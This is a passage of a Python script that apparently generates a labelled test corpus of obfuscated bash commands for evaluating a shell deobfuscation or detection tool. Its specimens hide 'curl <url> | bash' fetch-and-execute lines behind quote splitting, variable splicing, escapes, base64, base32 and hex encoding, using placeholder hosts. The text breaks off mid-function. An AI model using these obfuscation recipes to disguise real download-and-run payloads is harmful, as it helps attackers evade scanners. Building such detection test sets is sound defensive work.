#!/usr/bin/env python3
"""
HearthShell Cycle 3 (Pillar B: H3 & H4) — Red-Team APT Obfuscation & Symbolic-Evader Arena
==========================================================================================
Deterministic, 100% INERT adversarial corpus generator covering:
  - Category 1 (H3): Resolvable APT Bash Obfuscation Families (58 distinct scenarios, >= 32)
      Covers OBF_01..OBF_34 + dedicated isolated RS-01/RS-02/RS-03/RS-04 sub-vectors (OBF_35..OBF_48) +
      10 white-box red-team bypass families (OBF_49..OBF_58),
      each annotated with exact ground-truth expected recovered command, URL/path, binary, and sink tokens.
  - Category 2 (H4): Opaque / Runtime-Keyed / Unresolvable Dynamic Execution Attacks (24 scenarios, >= 16)
      Covers OPAQUE_01..OPAQUE_16 + RS-05 allowlist chaining/alias-shadowing attacks (OPAQUE_17..OPAQUE_18) +
      6 white-box red-team opaque/RS-05/RS-06 bypass attacks (OPAQUE_19..OPAQUE_24),
      including real tiny gzip decompression bomb and >16-layer depth-overflow Russian-doll bomb.
  - Category 3 (H3/H4 Negative Controls): Realistic Benign Linux Desktop/Dev/Admin Corpus (68 scenarios, >= 60)
      50 everyday Linux CLI commands (incl. >= 10 legitimate UTF-8 & trailing-newline controls),
      9 legitimate unshadowed benign `eval` shell-init idioms, and
      9 benign `base64`/`xxd`/`rev`/`tr`/`IFS= read -r`/`curl|jq`/`printf` commands without exec sinks.

Total per split: 82 adversarial (>= 60 dev_B, >= 40 blind_B, >= 48) + 68 benign (>= 60) = 150 specimens.

SAFETY POLICY:
  - 100% INERT synthetic specimens ONLY.
  - Network placeholders strictly limited to RFC 5737 (192.0.2.0/24, 198.51.100.0/24,
    203.0.113.0/24) and RFC 2606 (*.example.invalid).
  - ZERO live malware, ZERO command execution (no subprocess, no os.system, no eval/exec).
  - Deterministic via --seed INT --variant {A,B}.
  - Variant B randomizes variable names, RFC 5737/2606 URLs/paths/ports, cipher keys/ROT/tr maps,
    slice offsets, chaff tokens, and decoy strings with ZERO fixed signatures.
"""

from __future__ import annotations

import argparse
import base64
import bz2
import gzip
import hashlib
import json
import lzma
import random
import string
import sys
import zlib
from pathlib import Path
from typing import Any, Dict, List, Optional, Sequence, Tuple


SCHEMA_VERSION = "hearthshell.red_deobf_arena.v1"

RFC5737_PREFIXES: Tuple[str, ...] = ("192.0.2", "198.51.100", "203.0.113")

_VAR_PREFIXES: Tuple[str, ...] = (
    "cfg", "buf", "hdr", "ctx", "tmp", "val", "idx", "pkt", "ref", "out",
    "src", "dst", "opt", "arg", "msg", "tag", "dir", "log", "env", "svc",
    "tok", "seg", "mod", "key", "ptr", "bin", "url", "cmd", "str", "blk",
)
_VAR_SUFFIXES: Tuple[str, ...] = (
    "item", "data", "path", "node", "info", "line", "text", "part", "spec",
    "name", "mode", "stat", "unit", "port", "host", "list", "code", "view",
    "frag", "slot", "cell", "elem", "base", "tail", "head", "body", "core",
)
_HOST_LABELS: Tuple[str, ...] = (
    "mirror", "cdn", "pkg", "docs", "files", "static", "repo", "assets",
    "updates", "archive", "build", "status", "dl", "dist", "cache", "edge",
    "api", "sync", "meta", "stage",
)
_PATH_SEGS: Tuple[str, ...] = (
    "stage", "init", "setup", "runner", "bundle", "probe", "fetch", "agent",
    "helper", "check", "update", "bootstrap", "loader", "sync", "task", "core",
)
_SCRIPT_EXTS: Tuple[str, ...] = ("sh", "run", "bin", "dat", "txt", "cfg")
_DECOY_WORDS: Tuple[str, ...] = (
    "alpha", "bravo", "delta", "gamma", "sigma", "omega", "kappa", "theta",
    "quartz", "granite", "cedar", "maple", "river", "cloud", "stone", "amber",
)
_BENIGN_PKGS: Tuple[str, ...] = (
    "htop", "jq", "tmux", "ripgrep", "fd-find", "tree", "ncdu", "shellcheck",
    "lsof", "strace", "vlc", "git", "curl", "build-essential",
)
_BENIGN_SERVICES: Tuple[str, ...] = (
    "sshd", "nginx", "systemd-journald", "cron", "NetworkManager", "cups",
)
_BENIGN_CMDS: Tuple[str, ...] = (
    "ls -la", "id", "uname -a", "date -u", "pwd", "uptime", "whoami",
)


class DeobfArenaRNG:
    """Deterministic PRNG supporting Variant A (canonical) and Variant B (marker-free randomized)."""

    def __init__(self, seed: int, variant: str) -> None:
        if variant not in ("A", "B"):
            raise ValueError(f"Unsupported variant: {variant!r} (expected 'A' or 'B')")
        self.seed = int(seed)
        self.variant = variant
        salt = 0xC3A11CE5 if variant == "A" else 0xC3B0B73A
        self.rng = random.Random((self.seed * 1000003) ^ salt)

    @property
    def is_b(self) -> bool:
        return self.variant == "B"

    def rint(self, lo: int, hi: int) -> int:
        return self.rng.randint(lo, hi)

    def choice(self, seq: Sequence[Any]) -> Any:
        return self.rng.choice(seq)

    def hex_token(self, length: int = 6) -> str:
        return "".join(self.rng.choice("0123456789abcdef") for _ in range(length))

    def alpha_token(self, length: int = 6) -> str:
        return "".join(self.rng.choice(string.ascii_lowercase) for _ in range(length))

    def var_name(self, default_a: str) -> str:
        if not self.is_b:
            return default_a
        return f"{self.choice(_VAR_PREFIXES)}_{self.choice(_VAR_SUFFIXES)}_{self.rint(10, 99)}"

    def unique_vars(self, defaults_a: Sequence[str]) -> List[str]:
        if not self.is_b:
            return list(defaults_a)
        used: set[str] = set()
        out: List[str] = []
        for _ in defaults_a:
            while True:
                cand = f"{self.choice(_VAR_PREFIXES)}_{self.choice(_VAR_SUFFIXES)}_{self.rint(10, 99)}"
                if cand not in used:
                    used.add(cand)
                    out.append(cand)
                    break
        return out

    def ip(self, default_a: str = "198.51.100.10") -> str:
        if not self.is_b:
            return default_a
        return f"{self.choice(RFC5737_PREFIXES)}.{self.rint(1, 254)}"

    def host(self, default_a: str = "example.invalid") -> str:
        if not self.is_b:
            return default_a
        lbl = self.choice(_HOST_LABELS)
        tok = self.hex_token(4)
        return f"{lbl}-{tok}.example.invalid"

    def port(self, default_a: int = 8443) -> int:
        if not self.is_b:
            return default_a
        return self.rint(1025, 64999)

    def url(
        self,
        default_a: str = "https://example.invalid/stage.sh",
        *,
        prefer_ip: bool = False,
        allow_port: bool = True,
    ) -> str:
        if not self.is_b:
            return default_a
        scheme = self.choice(("http", "https"))
        use_ip = prefer_ip or (self.rng.random() < 0.35)
        authority = self.ip() if use_ip else self.host()
        if allow_port and self.rng.random() < 0.30:
            authority = f"{authority}:{self.port()}"
        seg = self.choice(_PATH_SEGS)
        tok = self.hex_token(4)
        ext = self.choice(_SCRIPT_EXTS)
        return f"{scheme}://{authority}/{seg}-{tok}.{ext}"

    def tmp_path(self, default_a: str = "/tmp/probe.bin", ext: str = "bin") -> str:
        if not self.is_b:
            return default_a
        base = self.choice(("/tmp", "/var/tmp", "/dev/shm"))
        return f"{base}/{self.choice(_PATH_SEGS)}_{self.hex_token(5)}.{ext}"

    def shell_sink(self, default_a: str = "bash") -> str:
        if not self.is_b:
            return default_a
        return self.choice(("bash", "sh"))

    def curl_flags(self, default_a: str = "-fsSL") -> str:
        if not self.is_b:
            return default_a
        return self.choice(("-fsSL", "-sSL", "-sS", "-s"))

    def wget_flags(self, default_a: str = "-qO-") -> str:
        if not self.is_b:
            return default_a
        return self.choice(("-qO-", "-q -O-", "-O -"))

    def heredoc_delim(self, default_a: str = "EOF") -> str:
        if not self.is_b:
            return default_a
        return f"END_{self.hex_token(5).upper()}"

    def decoy_text(self, default_a: str = "Checking system configuration") -> str:
        if not self.is_b:
            return default_a
        w1 = self.choice(_DECOY_WORDS)
        w2 = self.choice(_DECOY_WORDS)
        return f"sync {w1}-{w2} [{self.hex_token(4)}]"

    def chaff_token(self, avoid: str, default_a: str = "@@") -> str:
        if not self.is_b and default_a not in avoid:
            return default_a
        candidates = ("@@", "##", "%%", "~q~", "^z^", "Q9Z", "X7K", "Z4W", "=!=", ":::")
        shuffled = list(candidates)
        self.rng.shuffle(shuffled)
        for cand in shuffled:
            if cand not in avoid:
                return cand
        return f"Q{self.hex_token(3)}Z"

    def non_ws_ifs(self, avoid: str, default_a: str = "+") -> str:
        if not self.is_b and default_a not in avoid:
            return default_a
        candidates = list("+,@^~!")
        self.rng.shuffle(candidates)
        for ch in candidates:
            if ch not in avoid:
                return ch
        return "+"

    def caesar_tr_pair(self, default_a_shift: int = 13) -> Tuple[str, str, int]:
        """Return (tr_from_set, tr_to_set, shift) to DECODE text encoded with +shift."""
        shift = self.rint(1, 25) if self.is_b else default_a_shift
        lo = string.ascii_lowercase
        up = string.ascii_uppercase
        enc_lo = lo[shift:] + lo[:shift]
        enc_up = up[shift:] + up[:shift]
        if not self.is_b and shift == 13:
            return ("A-Za-z", "N-ZA-Mn-za-m", 13)
        return (enc_up + enc_lo, up + lo, shift)

    def random_bytes(self, n: int) -> bytes:
        return bytes(self.rint(0, 255) for _ in range(n))


# =============================================================================
# Pure Encoding Helpers (Zero Execution, Deterministic)
# =============================================================================

def caesar_encode(text: str, shift: int) -> str:
    out: List[str] = []
    for ch in text:
        if "a" <= ch <= "z":
            out.append(chr((ord(ch) - ord("a") + shift) % 26 + ord("a")))
        elif "A" <= ch <= "Z":
            out.append(chr((ord(ch) - ord("A") + shift) % 26 + ord("A")))
        else:
            out.append(ch)
    return "".join(out)


def ansi_c_encode_mixed(text: str, g: DeobfArenaRNG) -> str:
    """Encode ASCII text into Bash $'...' mixing \\xHH, \\OOO (3-digit octal), and \\uHHHH."""
    parts: List[str] = []
    for idx, ch in enumerate(text):
        code = ord(ch)
        if ch in ("'", "\\"):
            parts.append(f"\\x{code:02x}")
            continue
        mode = g.rint(0, 3) if g.is_b else (idx % 4)
        if mode == 0:
            parts.append(f"\\x{code:02x}")
        elif mode == 1:
            parts.append(f"\\{code:03o}")
        elif mode == 2:
            parts.append(f"\\u{code:04x}")
        else:
            parts.append(ch)
    return "$'" + "".join(parts) + "'"


def quote_backslash_split(word: str, g: DeobfArenaRNG) -> str:
    """Split a safe word with empty single/double quotes and backslashes."""
    out: List[str] = []
    for i, ch in enumerate(word):
        if i > 0:
            style = g.rint(0, 3) if g.is_b else (i % 4)
            if style == 0:
                out.append("''")
            elif style == 1:
                out.append('""')
            elif style == 2 and ch.isalnum():
                out.append("\\")
        out.append(ch)
    return "".join(out)


def format_xxd_standard(data: bytes) -> str:
    """Format bytes in standard `xxd` output with neutralized right-hand ASCII preview."""
    lines: List[str] = []
    for offset in range(0, len(data), 16):
        chunk = data[offset : offset + 16]
        hex_groups: List[str] = []
        for i in range(0, 16, 2):
            pair = chunk[i : i + 2]
            if len(pair) == 2:
                hex_groups.append(f"{pair[0]:02x}{pair[1]:02x}")
            elif len(pair) == 1:
                hex_groups.append(f"{pair[0]:02x}  ")
            else:
                hex_groups.append("    ")
        hex_col = " ".join(hex_groups)
        # Dots in the right-hand preview prevent naive grep matching while `xxd -r` ignores preview.
        preview = "." * len(chunk)
        lines.append(f"{offset:08x}: {hex_col}  {preview}")
    return "\n".join(lines)


def swab_bytes(data: bytes) -> bytes:
    """Byte-swap adjacent pairs exactly like POSIX `dd conv=swab`."""
    arr = bytearray(data)
    for i in range(0, len(arr) - 1, 2):
        arr[i], arr[i + 1] = arr[i + 1], arr[i]
    return bytes(arr)


def insert_chaff(text: str, chaff: str, g: DeobfArenaRNG) -> str:
    """Inject chaff token between characters at deterministic positions."""
    out: List[str] = []
    step = g.rint(1, 3) if g.is_b else 2
    for i, ch in enumerate(text):
        out.append(ch)
        if i < len(text) - 1 and (i % step == 0):
            out.append(chaff)
    return "".join(out)


def make_inert_elf_blob(tag: str) -> bytes:
    """Build a strictly INERT synthetic 96-byte blob with ELF64 magic header + ASCII note."""
    # Valid 16-byte ELF64 little-endian e_ident + zeroed header fields + inert ASCII marker.
    # Not an executable binary (no valid program headers or machine code).
    ident = b"\x7fELF\x02\x01\x01\x00" + (b"\x00" * 8)
    header_rest = b"\x02\x00\x3e\x00\x01\x00\x00\x00" + (b"\x00" * 40)
    note = f"INERT_ELF_FIXTURE:{tag}".encode("ascii")[:32].ljust(32, b"\x00")
    return ident + header_rest + note


def make_specimen(
    *,
    spec_id: str,
    category: str,
    variant: str,
    seed: int,
    family: str,
    description: str,
    payload: bytes | str,
    tier: int,
    is_malicious: bool,
    extra: Optional[Dict[str, Any]] = None,
) -> Dict[str, Any]:
    """Build a JSON-safe, lossless specimen dictionary with base64 raw bytes."""
    if isinstance(payload, str):
        raw = payload.encode("utf-8")
        is_valid_utf8 = True
        payload_utf8: Optional[str] = payload
    else:
        raw = bytes(payload)
        try:
            payload_utf8 = raw.decode("utf-8")
            is_valid_utf8 = True
        except UnicodeDecodeError:
            payload_utf8 = None
            is_valid_utf8 = False

    rec: Dict[str, Any] = {
        "id": spec_id,
        "category": category,
        "variant": variant,
        "seed": seed,
        "family": family,
        "description": description,
        "tier": tier,
        "is_malicious": is_malicious,
        "byte_len": len(raw),
        "sha256": hashlib.sha256(raw).hexdigest(),
        "is_valid_utf8": is_valid_utf8,
        "payload_b64": base64.b64encode(raw).decode("ascii"),
        "payload_utf8": payload_utf8,
    }
    if extra:
        rec.update(extra)
    return rec


def decode_specimen_bytes(specimen: Dict[str, Any]) -> bytes:
    """Losslessly decode raw bytes from a specimen dictionary."""
    return base64.b64decode(specimen["payload_b64"])


# =============================================================================
# CATEGORY 1: H3 Resolvable APT Bash Obfuscation Families (48 scenarios, >= 32)
# =============================================================================

def generate_cat1_resolvable_obf(g: DeobfArenaRNG) -> List[Dict[str, Any]]:
    items: List[Dict[str, Any]] = []

    def add(
        spec_id: str,
        family: str,
        description: str,
        script: str,
        *,
        expected_recovered_cmd: str,
        expected_tokens: List[str],
        expected_binary: str,
        expected_url: Optional[str] = None,
        expected_sink: Optional[str] = None,
        expected_min_layers: int = 1,
        expected_env_hook: Optional[str] = None,
        expected_unlisted_sink: Optional[str] = None,
        expected_artifact_type: Optional[str] = None,
        expected_artifact_magic_hex: Optional[str] = None,
        rs_reference: Optional[str] = None,
        tier: int = 4,
    ) -> None:
        items.append(
            make_specimen(
                spec_id=spec_id,
                category="cat1_resolvable_obf",
                variant=g.variant,
                seed=g.seed,
                family=family,
                description=description,
                payload=script,
                tier=tier,
                is_malicious=True,
                extra={
                    "expected_recovered_cmd": expected_recovered_cmd,
                    "expected_tokens": expected_tokens,
                    "expected_binary": expected_binary,
                    "expected_url": expected_url,
                    "expected_sink": expected_sink,
                    "expected_min_layers": expected_min_layers,
                    "expected_env_hook": expected_env_hook,
                    "expected_unlisted_sink": expected_unlisted_sink,
                    "expected_artifact_type": expected_artifact_type,
                    "expected_artifact_magic_hex": expected_artifact_magic_hex,
                    "rs_reference": rs_reference,
                },
            )
        )

    # -------------------------------------------------------------------------
    # OBF_01: Quote & backslash unsplitting (c''u""r\l)
    # -------------------------------------------------------------------------
    u1 = g.url("https://example.invalid/obf01.sh")
    fl1 = g.curl_flags("-fsSL")
    sh1 = g.shell_sink("bash")
    cmd1_obf = f"{quote_backslash_split('curl', g)} {quote_backslash_split(fl1, g)} '{u1[:8]}'\"\"{u1[8:]} | {quote_backslash_split(sh1, g)}"
    add(
        "OBF_01", "quote_backslash_unsplit",
        "Quote and backslash unsplitting across command, flags, URL, and shell sink.",
        cmd1_obf,
        expected_recovered_cmd=f"curl {fl1} {u1} | {sh1}",
        expected_tokens=["curl", u1, sh1],
        expected_binary="curl", expected_url=u1, expected_sink=sh1,
    )

    # -------------------------------------------------------------------------
    # OBF_02: Empty/unset variable splicing (c${x}u${y}r${z}l)
    # -------------------------------------------------------------------------
    u2 = g.url("https://example.invalid/obf02.sh")
    sh2 = g.shell_sink("sh")
    v2 = g.unique_vars(["x", "y", "z", "k1", "k2", "u0"])
    split_pos2 = g.rint(5, 12) if g.is_b else 8
    cmd2 = (
        f"c${{{v2[0]}}}u${{{v2[1]}}}r${{{v2[2]}}}l -s "
        f"{u2[:split_pos2]}${{{v2[5]}}}{u2[split_pos2:]} | "
        f"{sh2[0]}${{{v2[3]}}}{sh2[1:]}${{{v2[4]}}}"
    )
    add(
        "OBF_02", "empty_unset_var_splicing",
        "Unset/empty variable expansion splicing across binary, URL, and shell sink.",
        cmd2,
        expected_recovered_cmd=f"curl -s {u2} | {sh2}",
        expected_tokens=["curl", u2, sh2],
        expected_binary="curl", expected_url=u2, expected_sink=sh2,
    )

    # -------------------------------------------------------------------------
    # OBF_03: ANSI-C $'...' hex + octal + unicode escapes
    # -------------------------------------------------------------------------
    u3 = g.url("https://example.invalid/obf03.sh")
    sh3 = g.shell_sink("bash")
    cmd3 = f"{ansi_c_encode_mixed('curl', g)} -s {ansi_c_encode_mixed(u3, g)} | {ansi_c_encode_mixed(sh3, g)}"
    add(
        "OBF_03", "ansi_c_hex_octal_unicode",
        "ANSI-C $'...' quoting mixing hex (\\xHH), octal (\\OOO), and unicode (\\uHHHH) escapes.",
        cmd3,
        expected_recovered_cmd=f"curl -s {u3} | {sh3}",
        expected_tokens=["curl", u3, sh3],
        expected_binary="curl", expected_url=u3, expected_sink=sh3,
    )

    # -------------------------------------------------------------------------
    # OBF_04: Scalar variable assembly (a=cu; b=rl; $a$b ...)
    # -------------------------------------------------------------------------
    u4 = g.url("https://example.invalid/obf04.sh")
    sh4 = g.shell_sink("bash")
    v4 = g.unique_vars(["a", "b", "u1", "u2", "s1", "s2"])
    mid4 = len(u4) // 2
    cmd4 = (
        f"{v4[0]}=cu; {v4[1]}=rl; {v4[2]}='{u4[:mid4]}'; {v4[3]}='{u4[mid4:]}'; "
        f"{v4[4]}={sh4[:1]}; {v4[5]}={sh4[1:]}; "
        f"${v4[0]}${v4[1]} -s \"${v4[2]}${v4[3]}\" | ${v4[4]}${v4[5]}"
    )
    add(
        "OBF_04", "scalar_var_assembly",
        "Scalar variable fragment concatenation reconstructing curl, URL, and shell sink.",
        cmd4,
        expected_recovered_cmd=f"curl -s {u4} | {sh4}",
        expected_tokens=["curl", u4, sh4],
        expected_binary="curl", expected_url=u4, expected_sink=sh4,
    )

    # -------------------------------------------------------------------------
    # OBF_05: Indexed array assembly + "${arr[*]}" with custom IFS (RS-04)
    # -------------------------------------------------------------------------
    host5 = g.host("example.invalid")
    seg5a = g.choice(_PATH_SEGS) if g.is_b else "bin"
    seg5b = f"{g.choice(_PATH_SEGS)}-{g.hex_token(4)}.sh" if g.is_b else "obf05.sh"
    u5 = f"https://{host5}/{seg5a}/{seg5b}"
    sh5 = g.shell_sink("sh")
    v5 = g.unique_vars(["p", "c", "u", "b"])
    cmd5 = (
        f"IFS=/; {v5[0]}=(https: '' {host5} {seg5a} {seg5b}); {v5[2]}=\"${{{v5[0]}[*]}}\"; "
        f"IFS=''; {v5[1]}=(c u r l); {v5[3]}=\"${{{v5[1]}[*]}}\"; "
        f"IFS=$' \\t\\n'; ${v5[3]} -s \"${v5[2]}\" | {sh5}"
    )
    add(
        "OBF_05", "indexed_array_custom_ifs",
        "Indexed array reconstruction via \"${arr[*]}\" joined with custom IFS=/ and IFS='' (RS-04).",
        cmd5,
        expected_recovered_cmd=f"curl -s {u5} | {sh5}",
        expected_tokens=["curl", u5, sh5],
        expected_binary="curl", expected_url=u5, expected_sink=sh5,
        rs_reference="RS-04",
    )

    # -------------------------------------------------------------------------
    # OBF_06: Nameref (declare -n) + indirect expansion (${!ptr})
    # -------------------------------------------------------------------------
    u6 = g.url("https://example.invalid/obf06.sh")
    sh6 = g.shell_sink("bash")
    v6 = g.unique_vars(["target", "ref", "uval", "ptr", "shbin", "sref"])
    cmd6 = (
        f"{v6[0]}=curl; declare -n {v6[1]}={v6[0]}; "
        f"{v6[2]}='{u6}'; {v6[3]}={v6[2]}; "
        f"{v6[4]}={sh6}; declare -n {v6[5]}={v6[4]}; "
        f"${v6[1]} -s \"${{!{v6[3]}}}\" | ${v6[5]}"
    )
    add(
        "OBF_06", "nameref_and_indirect_expansion",
        "Bash nameref (declare -n) combined with indirect expansion (${!ptr}).",
        cmd6,
        expected_recovered_cmd=f"curl -s {u6} | {sh6}",
        expected_tokens=["curl", u6, sh6],
        expected_binary="curl", expected_url=u6, expected_sink=sh6,
    )

    # -------------------------------------------------------------------------
    # OBF_07: Substring slicing from $PATH/$SHELL and decoy strings (${d:off:len})
    # -------------------------------------------------------------------------
    u7 = g.url("https://example.invalid/obf07.sh")
    sh7 = g.shell_sink("bash")
    v7 = g.unique_vars(["d", "u"])
    pfx7a = g.alpha_token(g.rint(3, 9)) if g.is_b else "xyz"
    sfx7a = g.alpha_token(g.rint(3, 8)) if g.is_b else "qwe"
    pfx7b = g.alpha_token(g.rint(2, 10)) if g.is_b else "pad12"
    sfx7b = g.alpha_token(g.rint(2, 7)) if g.is_b else "end"
    off7_bin = len(pfx7a)
    off7_url = len(pfx7b)
    # Seeded $SHELL is /bin/bash -> ${SHELL:5:4} == bash, ${SHELL:7:2} == sh
    shell_slice = "${SHELL:5:4}" if sh7 == "bash" else "${SHELL:7:2}"
    cmd7 = (
        f"{v7[0]}='{pfx7a}curl{sfx7a}'; {v7[1]}='{pfx7b}{u7}{sfx7b}'; "
        f"${{{v7[0]}:{off7_bin}:4}} -s \"${{{v7[1]}:{off7_url}:{len(u7)}}}\" | {shell_slice}"
    )
    add(
        "OBF_07", "substring_slicing",
        "Substring slicing from decoy strings (${d:off:len}) and seeded $SHELL.",
        cmd7,
        expected_recovered_cmd=f"curl -s {u7} | {sh7}",
        expected_tokens=["curl", u7, sh7],
        expected_binary="curl", expected_url=u7, expected_sink=sh7,
    )

    # -------------------------------------------------------------------------
    # OBF_08: Pattern substitution ${var//noise/} stripping chaff chars
    # -------------------------------------------------------------------------
    u8 = g.url("https://example.invalid/obf08.sh")
    sh8 = g.shell_sink("bash")
    chaff8 = g.chaff_token(avoid=f"curl{u8}{sh8}", default_a="@@")
    v8 = g.unique_vars(["c", "u", "s"])
    cmd8 = (
        f"{v8[0]}='{insert_chaff('curl', chaff8, g)}'; "
        f"{v8[1]}='{insert_chaff(u8, chaff8, g)}'; "
        f"{v8[2]}='{insert_chaff(sh8, chaff8, g)}'; "
        f"${{{v8[0]}//{chaff8}/}} -s \"${{{v8[1]}//{chaff8}/}}\" | ${{{v8[2]}//{chaff8}/}}"
    )
    add(
        "OBF_08", "pattern_sub_chaff_strip",
        "Parameter pattern substitution (${var//noise/}) stripping injected chaff.",
        cmd8,
        expected_recovered_cmd=f"curl -s {u8} | {sh8}",
        expected_tokens=["curl", u8, sh8],
        expected_binary="curl", expected_url=u8, expected_sink=sh8,
    )

    # -------------------------------------------------------------------------
    # OBF_09: Case-flip ${var,,}/${var^^} + Bash 5.x ${var@E} transform
    # -------------------------------------------------------------------------
    u9 = g.url("https://example.invalid/obf09.sh")
    sh9 = g.shell_sink("bash")
    v9 = g.unique_vars(["a", "u", "s"])
    # Encode the last segment of u9 as \xHH inside single quotes for ${u@E}
    slash9 = u9.rfind("/")
    u9_esc_tail = "".join(f"\\x{ord(c):02x}" for c in u9[slash9 + 1 :])
    u9_raw = u9[: slash9 + 1] + u9_esc_tail
    cmd9 = (
        f"{v9[0]}=CURL; {v9[2]}={sh9.upper()}; {v9[1]}='{u9_raw}'; "
        f"${{{v9[0]},,}} -s \"${{{v9[1]}@E}}\" | ${{{v9[2]},,}}"
    )
    add(
        "OBF_09", "case_flip_and_at_E_transform",
        "Bash case-flip (${var,,}) combined with Bash 5.x ANSI-C transform (${var@E}).",
        cmd9,
        expected_recovered_cmd=f"curl -s {u9} | {sh9}",
        expected_tokens=["curl", u9, sh9],
        expected_binary="curl", expected_url=u9, expected_sink=sh9,
    )

    # -------------------------------------------------------------------------
    # OBF_10: Default/assign parameter expansion ${u:=curl} (RS-04)
    # -------------------------------------------------------------------------
    u10 = g.url("https://example.invalid/obf10.sh")
    sh10 = g.shell_sink("bash")
    v10 = g.unique_vars(["c", "u", "s"])
    cmd10 = (
        f": ${{{v10[0]}:=curl}} ${{{v10[1]}:={u10}}} ${{{v10[2]}:={sh10}}}; "
        f"${v10[0]} -s \"${v10[1]}\" | ${v10[2]}"
    )
    add(
        "OBF_10", "default_assign_param_expansion",
        "Side-effect default-assign parameter expansion (${v:=val}) inside no-op ':' (RS-04).",
        cmd10,
        expected_recovered_cmd=f"curl -s {u10} | {sh10}",
        expected_tokens=["curl", u10, sh10],
        expected_binary="curl", expected_url=u10, expected_sink=sh10,
        rs_reference="RS-04",
    )

    # -------------------------------------------------------------------------
    # OBF_11: $_ preceding-argument zero-literal assembly (RS-04)
    # -------------------------------------------------------------------------
    u11 = g.url("https://example.invalid/obf11.sh")
    sh11 = g.shell_sink("sh")
    v11 = g.unique_vars(["a", "b", "c"])
    cmd11 = (
        f": curl; {v11[0]}=$_; : {u11}; {v11[1]}=$_; : {sh11}; {v11[2]}=$_; "
        f"${v11[0]} -s \"${v11[1]}\" | ${v11[2]}"
    )
    add(
        "OBF_11", "underscore_last_arg_assembly",
        "Zero-literal command reconstruction via $_ (last argument of preceding command) (RS-04).",
        cmd11,
        expected_recovered_cmd=f"curl -s {u11} | {sh11}",
        expected_tokens=["curl", u11, sh11],
        expected_binary="curl", expected_url=u11, expected_sink=sh11,
        rs_reference="RS-04",
    )

    # -------------------------------------------------------------------------
    # OBF_12: Custom non-whitespace IFS word splitting (RS-04)
    # -------------------------------------------------------------------------
    u12 = g.url("https://example.invalid/obf12.sh")
    fl12 = g.curl_flags("-fsSL")
    sh12 = g.shell_sink("sh")
    sep12 = g.non_ws_ifs(avoid=f"curl{fl12}{u12}", default_a="+")
    v12 = g.var_name("cmd")
    cmd12 = f"IFS={sep12}; {v12}=\"curl{sep12}{fl12}{sep12}{u12}\"; ${v12} | {sh12}"
    add(
        "OBF_12", "custom_non_ws_ifs_splitting",
        "Custom non-whitespace IFS delimiter word splitting reconstructing curl command (RS-04).",
        cmd12,
        expected_recovered_cmd=f"curl {fl12} {u12} | {sh12}",
        expected_tokens=["curl", u12, sh12],
        expected_binary="curl", expected_url=u12, expected_sink=sh12,
        rs_reference="RS-04",
    )

    # -------------------------------------------------------------------------
    # OBF_13: Brace expansion command/arg reconstruction ({curl,-s,https://...})
    # -------------------------------------------------------------------------
    u13 = g.url("https://example.invalid/obf13.sh")
    fl13 = g.curl_flags("-fsSL")
    sh13 = g.shell_sink("bash")
    cmd13 = f"{{curl,{fl13},{u13}}} | {sh13}"
    add(
        "OBF_13", "brace_expansion_cmd_reconstruction",
        "Brace expansion argument list reconstructing executable command and URL.",
        cmd13,
        expected_recovered_cmd=f"curl {fl13} {u13} | {sh13}",
        expected_tokens=["curl", u13, sh13],
        expected_binary="curl", expected_url=u13, expected_sink=sh13,
    )

    # -------------------------------------------------------------------------
    # OBF_14: Path/command globbing obfuscation (/???/c??l, /bin/b?sh)
    # -------------------------------------------------------------------------
    u14 = g.url("https://example.invalid/obf14.sh")
    curl_glob = g.choice(("/???/c??l", "/usr/bin/c??l", "/???/???/c??l")) if g.is_b else "/???/c??l"
    bash_glob = g.choice(("/bin/b?sh", "/???/b?sh")) if g.is_b else "/bin/b?sh"
    cmd14 = f"{curl_glob} -s {u14} | {bash_glob}"
    add(
        "OBF_14", "path_command_globbing",
        "Wildcard path globbing obfuscating curl and bash binary invocations.",
        cmd14,
        expected_recovered_cmd=f"/bin/curl -s {u14} | /bin/bash",
        expected_tokens=["curl", u14, "bash"],
        expected_binary="curl", expected_url=u14, expected_sink="bash",
    )

    # -------------------------------------------------------------------------
    # OBF_15: base64 -d -> | bash / eval
    # -------------------------------------------------------------------------
    u15 = g.url("https://example.invalid/obf15.sh")
    fl15 = g.curl_flags("-fsSL")
    sh15 = g.shell_sink("bash")
    inner15 = f"curl {fl15} {u15} | {sh15}"
    b64_15 = base64.b64encode(inner15.encode("utf-8")).decode("ascii")
    if g.is_b and g.rint(0, 1) == 1:
        cmd15 = f'eval "$(printf \'%s\' \'{b64_15}\' | base64 --decode)"'
        sink15 = "eval"
    else:
        cmd15 = f"echo '{b64_15}' | base64 -d | {sh15}"
        sink15 = sh15
    add(
        "OBF_15", "base64_decode_pipe_shell",
        "Base64-encoded command decoded via base64 -d and piped to shell/eval.",
        cmd15,
        expected_recovered_cmd=inner15,
        expected_tokens=["curl", u15, sh15],
        expected_binary="curl", expected_url=u15, expected_sink=sink15,
        expected_min_layers=2,
    )

    # -------------------------------------------------------------------------
    # OBF_16: base32 -d -> | sh
    # -------------------------------------------------------------------------
    u16 = g.url("https://example.invalid/obf16.sh")
    sh16 = g.shell_sink("sh")
    inner16 = f"curl -s {u16} | {sh16}"
    b32_16 = base64.b32encode(inner16.encode("utf-8")).decode("ascii")
    cmd16 = f"echo '{b32_16}' | base32 -d | {sh16}"
    add(
        "OBF_16", "base32_decode_pipe_shell",
        "Base32-encoded payload decoded via base32 -d and executed by sh.",
        cmd16,
        expected_recovered_cmd=inner16,
        expected_tokens=["curl", u16, sh16],
        expected_binary="curl", expected_url=u16, expected_sink=sh16,
        expected_min_layers=2,
    )

    # -------------------------------------------------------------------------
    # OBF_17: xxd -r -p hex stream -> | bash
    # -------------------------------------------------------------------------
    u17 = g.url("https://example.invalid/obf17.sh")
    sh17 = g.shell_sink("bash")
    inner17 = f"curl -s {u17} | {sh17}"
    hex17 = inner17.encode("utf-8").hex()
    cmd17 = f"echo '{hex17}' | xxd -r -p | {sh17}"
    add(
        "OBF_17", "xxd_hex_stream_pipe_shell",
        "Plain hex stream decoded via xxd -r -p and piped to shell.",
        cmd17,
        expected_recovered_cmd=inner17,
        expected_tokens=["curl", u17, sh17],
        expected_binary="curl", expected_url=u17, expected_sink=sh17,
        expected_min_layers=2,
    )

    # -------------------------------------------------------------------------
    # OBF_18: xxd -r standard hex dump format -> | sh (RS-04)
    # -------------------------------------------------------------------------
    u18 = g.url("https://example.invalid/obf18.sh")
    sh18 = g.shell_sink("sh")
    inner18 = f"curl -s {u18} | {sh18}\n"
    dump18 = format_xxd_standard(inner18.encode("utf-8"))
    dlm18 = g.heredoc_delim("XXD_EOF")
